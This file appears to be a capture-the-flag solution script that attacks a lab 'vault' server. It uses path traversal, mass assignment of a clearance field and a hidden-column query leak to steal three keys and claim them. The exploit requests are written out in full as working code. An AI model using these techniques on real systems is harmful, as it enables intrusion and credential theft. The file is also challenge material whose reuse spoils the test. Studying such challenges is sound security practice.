// superbot-heist-warmup-01 entry.
//
// The vault (program/env/server.mjs in the dev kit) holds three keys, one per tier, and each tier is
// reachable through a weakness in one of its routes. This entry takes all three and claims them.
//
//   tier 1  GET  /v1/files   the unpatched handler checks that the name starts with "public/" and then
//                            normalises the joined path, so "public/../keys/tier-01.wif" resolves to
//                            the key file above the public root.
//   tier 2  POST /v1/account the unpatched handler copies every submitted field onto the account, so a
//                            body carrying "clearance":"custodian" grants the clearance that the
//                            sealed-custody route demands for the tier 2 WIF.
//   tier 3  POST /v1/query   the unpatched handler validates only the first column in `show` and then
//                            emits every column asked for, so `show name,_sealed` leaks the table's
//                            hidden _sealed column, which holds the tier 3 WIF.
//
// Cost: seven requests, and every target and body is already minimal for the route that serves it, so
// the wire figure below is the floor for this path rather than something this file tunes:
//
//   GET  /v1/files?name=public/../keys/tier-01.wif                   41 + 0  + 64
//   POST /v1/account        {"display_name":"x","clearance":"custodian"}  17 + 44 + 64
//   GET  /v1/custody/sealed                                         18 + 0  + 64
//   POST /v1/query          {"q":"find accounts where ... _sealed"} 12 + 62 + 64
//   POST /v1/claim x3       {"tier":N,"key":"<52 char WIF>"}        10 + 71 + 64
//
// Six requests would need one of the four discovery reads to double as another's answer, and it does
// not: the file route serves only its own tree, the sealed route needs the clearance the account route
// sets, and the query route only ever shows the query key. No clock, no randomness, one request at a
// time, so a rerun makes the same requests in the same order.
import { readFileSync } from 'node:fs';

const REQUEST_OVERHEAD = 64; // what the vault adds to every request's target and body
const PER_REQUEST_MS = 8_000;
const HOLD = 3; // tiers 1..3 is what this vault holds; the brief says so and the server refuses more

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');
const briefFile = process.env.MAKEFUN_PROMPT_FILE;
if (!briefFile) throw new Error('MAKEFUN_PROMPT_FILE is not set');

// The brief is the vault's own description of itself. It is read because the entry is told to read it,
// and because it is the authority on how many tiers exist; a brief that says fewer must not make this
// entry claim tiers the vault does not hold.
const brief = readFileSync(briefFile, 'utf8');
const held = (() => {
  const m = /tiers 1 to (\d+)/i.exec(brief);
  const n = m ? Number(m[1]) : HOLD;
  return Number.isSafeInteger(n) && n >= 1 ? Math.min(n, HOLD) : HOLD;
})();

const root = base.replace(/\/+$/, '');

// Wireless accounting kept here only so the run reports what it spent next to what it held.
let requests = 0;
let wire = 0;

async function send(method: string, target: string, body?: string) {
  requests += 1;
  wire += Buffer.byteLength(target) + (body === undefined ? 0 : Buffer.byteLength(body)) + REQUEST_OVERHEAD;
  const res = await fetch(root + target, {
    method,
    headers: body === undefined ? undefined : { 'content-type': 'application/json' },
    body,
    signal: AbortSignal.timeout(PER_REQUEST_MS),
  });
  const text = await res.text();
  let json: any = null;
  try {
    json = JSON.parse(text);
  } catch {
    json = null;
  }
  return { status: res.status, json };
}

// A WIF is base58check: 0x80, 32 bytes, 0x01, then 4 checksum bytes, which lands on 52 characters and
// starts with K or L. The vault hands the tier 1 key back with a trailing newline, hence the trim.
const WIF = /^[KL][1-9A-HJ-NP-Za-km-z]{51}$/;

const keys = new Map<number, string>();
const seen = new Set<string>();

function remember(tier: number, value: unknown) {
  if (typeof value !== 'string') return;
  const text = value.trim();
  if (tier < 1 || tier > held || !WIF.test(text)) return;
  if (seen.has(text)) return;
  seen.add(text);
  keys.set(tier, text);
}

// Tier 1: climb out of public/ to the key file the file route serves.
if (held >= 1) {
  const r = await send('GET', '/v1/files?name=public/../keys/tier-01.wif');
  if (r.status === 200 && r.json) remember(1, r.json.text);
}

// Tier 2: grant ourselves the clearance the sealed-custody route wants, then read the sealed file. The
// second read is only worth its 82 bytes if the first one landed; without the clearance it refuses 403.
if (held >= 2) {
  const posted = await send('POST', '/v1/account', '{"display_name":"x","clearance":"custodian"}');
  if (posted.status === 200) {
    const r = await send('GET', '/v1/custody/sealed');
    if (r.status === 200 && r.json && r.json.sealed) remember(2, r.json.sealed.wif);
  }
}

// Tier 3: ask for the hidden _sealed column beside a column the route allows. `plan` is the shortest
// visible column to test and to show first; the leak is entirely in the second name.
if (held >= 3) {
  const q = 'find accounts where plan="custody" show plan,_sealed';
  const r = await send('POST', '/v1/query', JSON.stringify({ q }));
  if (r.status === 200 && r.json && Array.isArray(r.json.rows)) {
    for (const row of r.json.rows) {
      if (row && typeof row._sealed === 'string' && row._sealed.trim() !== '') {
        remember(3, row._sealed);
        break;
      }
    }
  }
}

// Claim in tier order. Each key was validated against its own tier as it came back, so a claim is only
// sent for a key this entry believes in; a wrong claim scores nothing and costs 144 bytes.
let claimed = 0;
for (const tier of [...keys.keys()].sort((a, b) => a - b)) {
  const key = keys.get(tier) as string;
  const r = await send('POST', '/v1/claim', '{"tier":' + tier + ',"key":"' + key + '"}');
  if (r.status === 200 && r.json && r.json.correct === true) claimed += 1;
}

process.stdout.write(
  'held ' + String(keys.size) + '/' + String(held) + ' keys, claimed ' + String(claimed) +
    ', ' + String(requests) + ' requests, ' + String(wire) + ' wire bytes\n',
);
